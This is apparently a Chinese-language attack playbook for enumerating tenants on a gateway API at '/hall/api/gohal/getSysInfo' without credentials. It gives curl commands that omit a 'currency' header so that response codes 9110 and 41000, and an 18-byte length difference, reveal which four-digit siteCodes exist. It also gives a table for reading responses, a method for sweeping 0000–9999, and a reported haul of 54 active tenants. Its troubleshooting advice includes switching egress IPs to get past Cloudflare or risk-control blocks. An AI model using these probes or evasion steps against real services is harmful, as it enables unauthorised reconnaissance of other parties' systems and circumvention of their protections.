# 省略 currency 头 → 9110/41000 双向差分构成租户存在性 oracle

## 1. 前置
- 零凭据；已知或猜测的 `siteCode` 数字（4 位）。
- **不要**带 `currency` 头 —— 这是本条的关键单变量。
- `curl -sk --noproxy '*'`；串行 ≥1s，避免触发限流。

## 2. 请求
```bash
G=https://<gateway-host>
# 存在租户
curl -sk --noproxy '*' -X POST "$G/hall/api/gohal/getSysInfo?siteCode=1522&os_type=4" \
  -H 'Content-Type: application/json' -d '{}' -w '\nHTTP=%{http_code} LEN=%{size_download}\n' -o r1.json

# 不存在租户
curl -sk --noproxy '*' -X POST "$G/hall/api/gohal/getSysInfo?siteCode=9999&os_type=4" \
  -H 'Content-Type: application/json' -d '{}' -w '\nHTTP=%{http_code} LEN=%{size_download}\n' -o r2.json
```

## 3. 判据表（省略 currency 头时）
| 观测 | 含义 |
|---|---|
| `9110` + 响应约 **107B** | siteCode **存在**且该租户被网关收录（租户枚举命中） |
| `41000` + 响应约 **125B** | siteCode **不存在** / 未开通（长度差 18B 是稳定指纹，比 code 更稳，不依赖错误码文案） |
| `code: 1` + 大响应体 | 该 (siteCode, currency) 组合已正常服务（带了 currency 或该租户单币种） |
| `404` | 打到了前端域或错误路由别名 |

⇒ 单向计数即可枚举全站活跃租户：本轮批量探测得 **54 个活跃 siteCode**；再用 9110/41000 二分即可判定任意 0000–9999 号段是否已开通。

## 4. 为什么不重复于既有"currency 头闸门"知识
- 已有认知：`currency` 头是 410099 设备闸/业务闸的唯一决定项（带上正确 currency 才进业务层）。
- 本条的差异点：**省略** currency 头时服务端并未统一报错，而是把"租户是否存在"编码进 `9110` vs `41000` 两个不同状态码 + 18B 响应长度差，形成**零凭据租户存在性 oracle**，即使拿不到任何业务数据也能测绘整站群。

## 5. 常见失败原因
| 现象 | 原因 |
|---|---|
| 全部返回 41000 | 多带了 currency 头或 Host 不对（Host 决定 41009110 分支） |
| 全部 9110 | 网关只校验站点不校验币种，退化信息量 |
| 403 / CF | 出口风控，换出口或降低速率 |
| 长度不稳定 | 错误文案含 traceId 等动态字段，应比对 code+固定长度区间而非精确字节 |

## 6. 边界
- 成立：租户存在性枚举（low）；无业务数据泄露。
- 未证明：不能读租户配置内容，不能跨租户越权。